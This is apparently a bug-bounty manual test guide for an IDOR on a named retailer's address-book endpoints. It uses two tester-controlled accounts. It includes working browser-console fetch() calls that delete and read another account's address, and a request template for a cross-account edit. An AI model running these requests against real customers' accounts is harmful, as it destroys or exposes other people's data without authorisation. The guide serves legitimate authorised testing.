# Manual Test Guide: Address-Delete IDOR

## Background

The Address-Delete endpoint was identified as an IDOR candidate during Phase 2 surface mapping. Automated testing is blocked because DataDome invalidates curl-based sessions within 2-3 minutes. This test must be run manually in a real browser.

**What we're testing**: Can Ted (customerNo 12984829) delete Roy's address (addressID "apartment", customerNo 12984866)?

**Expected vulnerable response**: `{"status":"ok"}` — the address is deleted despite Ted not owning it  
**Expected secure response**: `{"status":"error", ...}` or `{"status":"CSRF_TOKEN_MISMATCH"}` or similar rejection

---

## How the Endpoint Actually Works

From reverse-engineering `app.js`:

```javascript
// Called when "Delete" is clicked on an address in the dialog
var i = document.querySelector("input[name='csrf_token']").value;
var r = {
    AddressID: "apartment",   // the address to delete
    format: "ajax",
    csrf_token: i             // CSRF token from current page
};
// Builds: /Address-Delete?AddressID=apartment&format=ajax&csrf_token=TOKEN
// Then POSTs to that URL
```

The address ID ("apartment") is a **user-defined string label**, not a UUID. The server should validate that this addressID belongs to the currently logged-in user — but that's exactly what we're testing.

---

## Test Steps (Run in Browser)

### Setup

- **Browser 1** (Roy): Logged in as `0xcaphe+roy@proton.me` at ca.jbl.com
- **Browser 2** (Ted): Logged in as `0xCaphe-ywh-b281605e8c4e126f@yeswehack.ninja` at ca.jbl.com

Confirm Roy's "apartment" address exists by visiting `https://ca.jbl.com/en_CA/addressbook` in Browser 1.

---

### Step 1 — Get Ted's csrf_token

In **Ted's browser** (Browser 2):

1. Navigate to `https://ca.jbl.com/en_CA/addressbook`
2. Open DevTools → Console (F12)
3. Run:
   ```javascript
   document.querySelector("input[name='csrf_token']").value
   ```
4. Copy the token value (it's ~100 characters long)

---

### Step 2 — Run the Cross-Account Delete

Still in **Ted's browser**, in the DevTools Console, run:

```javascript
fetch(
  '/on/demandware.store/Sites-JB-CA-Site/en_CA/Address-Delete?AddressID=apartment&format=ajax&csrf_token=' 
  + document.querySelector("input[name='csrf_token']").value,
  {
    method: 'POST',
    headers: {'X-Bug-Bounty': 'BugBounty-Harman'}
  }
)
.then(r => r.json())
.then(d => console.log('RESULT:', JSON.stringify(d)))
.catch(e => console.log('ERROR:', e));
```

---

### Step 3 — Read the Response

**If IDOR is confirmed**:
```json
{"status": "ok"}
```
→ Ted successfully deleted Roy's address. Go to Roy's addressbook (Browser 1) and confirm "apartment" is gone.

**If NOT vulnerable (ownership validated)**:
```json
{"status": "error", "message": "Address not found"}
```
or similar error response. Roy's address should still be present.

**If session check failed**:
The response will be a full HTML login page (not JSON). This means the session expired — log back in and retry immediately.

---

### Step 4 — Verify in Roy's Browser

Regardless of the response, refresh Roy's addressbook in Browser 1:
```
https://ca.jbl.com/en_CA/addressbook
```

- **"apartment" gone** → IDOR confirmed (HIGH severity)
- **"apartment" still present** → Not vulnerable or session issue

---

## Also Test: Address-GetAddressDetails (Read IDOR)

While you have both browsers open, also test this read endpoint.

In **Ted's browser** console:

```javascript
fetch(
  '/on/demandware.store/Sites-JB-CA-Site/en_CA/Address-GetAddressDetails?addressID=apartment',
  { headers: {'X-Bug-Bounty': 'BugBounty-Harman'} }
)
.then(r => r.json())
.then(d => console.log('RESULT:', JSON.stringify(d)));
```

**If IDOR is confirmed**: Returns Roy's full address (name, street, city, postal code)  
**If NOT vulnerable**: Returns `{}` empty object (session-scoped)

Note: This was tested in a prior session and returned `{}` — but retesting with both fresh sessions is worthwhile since the earlier test may have been with an expired session.

---

## Also Test: Address-Edit Cross-Account (Write IDOR)

If Address-Delete or Address-GetAddressDetails are vulnerable, also test Address-Edit.

In **Ted's browser** console, first get a fresh dwcont token from the address edit page:

```javascript
// Navigate to Roy's address edit URL (Ted's browser)
fetch(
  '/on/demandware.store/Sites-JB-CA-Site/en_CA/Address-GetAddressDetails?addressID=apartment'
)
.then(r => r.json())
.then(d => console.log(d));
```

This would also confirm read access. If it returns data, the write path is:

```
POST /on/demandware.store/Sites-JB-CA-Site/en_CA/Address-Edit?format=ajax
Body: address1=CHANGED+BY+ATTACKER&city=Edmonton&...&addressid=apartment&csrf_token=TED_TOKEN
```

This level of write IDOR would be Critical severity.

---

## What to Document

After running the test, note:
1. The exact response JSON
2. Whether Roy's "apartment" address survived
3. Screenshot or copy of both responses (success or failure)
4. Timestamp

Results go into `docs/findings.md` under the IDOR section.
